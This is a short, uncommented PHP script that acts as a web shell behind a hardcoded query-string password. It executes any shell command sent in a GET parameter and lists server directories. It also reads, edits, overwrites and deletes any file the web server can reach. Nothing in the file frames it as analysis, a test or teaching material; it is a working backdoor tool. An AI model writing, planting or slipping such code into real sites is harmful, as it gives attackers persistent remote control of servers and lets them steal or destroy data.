<?php
if(($_GET['k']??'')!=='s3cr3t')die('no');
$d=$_GET['d']??getcwd(); $d=rtrim($d,'/'); if($d==='')$d='/';
$f=$_GET['f']??''; $a=$_GET['a']??'';
if(isset($_GET['c'])) echo '<pre>'.htmlspecialchars(shell_exec($_GET['c'])).'</pre>';
if($a=='w'&&$f) echo file_put_contents($f,$_GET['t'])?'saved':'fail';
if($a=='x'&&$f) echo unlink($f)?'deleted':'fail';
if($a=='r'&&$f){ $c=htmlspecialchars(file_get_contents($f));
 echo '<pre>'.$c.'</pre>';
 echo '<form method=get><input type=hidden name=k value=s3cr3t><input type=hidden name=d value="'.$d.'"><input type=hidden name=f value="'.$f.'"><textarea name=t rows=14 cols=100>'.$c.'</textarea><button name=a value=w>save</button></form>'; }
echo '<h3>'.$d.'</h3>';
echo '<form method=get><input type=hidden name=k value=s3cr3t><input type=hidden name=d value="'.$d.'"><input name=c size=70><button>run</button></form><table>';
echo '<tr><td><a href="?k=s3cr3t&d='.dirname($d).'">..</a></td><td></td></tr>';
foreach(scandir($d) as $i){ if($i=='.'||$i=='..')continue; $p="$d/$i";
 echo '<tr><td>';
 if(is_dir($p)) echo '<a href="?k=s3cr3t&d='.$p.'">'.$i.'/</a>';
 else echo '<a href="?k=s3cr3t&d='.$d.'&a=r&f='.$p.'">'.$i.'</a> <a href="?k=s3cr3t&d='.$d.'&a=x&f='.$p.'">del</a>';
 echo '</td><td>'.(is_dir($p)?'dir':filesize($p)).'</td></tr>';
}
echo '</table>';
